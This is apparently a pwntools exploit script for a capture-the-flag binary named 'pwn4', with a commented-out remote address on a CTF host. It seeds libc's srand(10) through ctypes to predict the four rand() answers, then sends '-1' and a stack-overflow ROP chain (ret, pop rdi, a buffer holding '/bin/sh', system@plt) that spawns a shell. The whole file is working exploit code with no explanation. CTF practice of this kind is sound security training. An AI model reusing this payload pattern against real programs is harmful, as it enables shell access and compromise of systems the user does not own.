



```python
from pwn import *
from LibcSearcher import *
import ctypes
context.log_level='debug'
context.arch='amd64'

# p=remote("6df5c4fdd5acade0dfa54895.tcp-ctf2.dasctf.com", 9999, ssl=True)
p=process('./pwn4')
e=ELF('./pwn4')
libc_func = ctypes.CDLL("/lib/x86_64-linux-gnu/libc.so.6")

pop_rdi = 0x0000000000400983
ret = 0x000000000040063e    
system_plt = e.plt['system']
p.sendlineafter("go\n" , b"nak")
# random.seed(10)
# rand = random.random()

libc_func.srand(10)
for i in range(4):
    p.sendlineafter("message:\n", str(libc_func.rand()).encode())


payload = b'/bin/sh\x00' + b'a' * 0x30 + p64(ret) + p64(pop_rdi) + p64(0x6010C0) + p64(system_plt)
p.sendline(b'-1')
p.sendline(payload)

p.interactive()

```

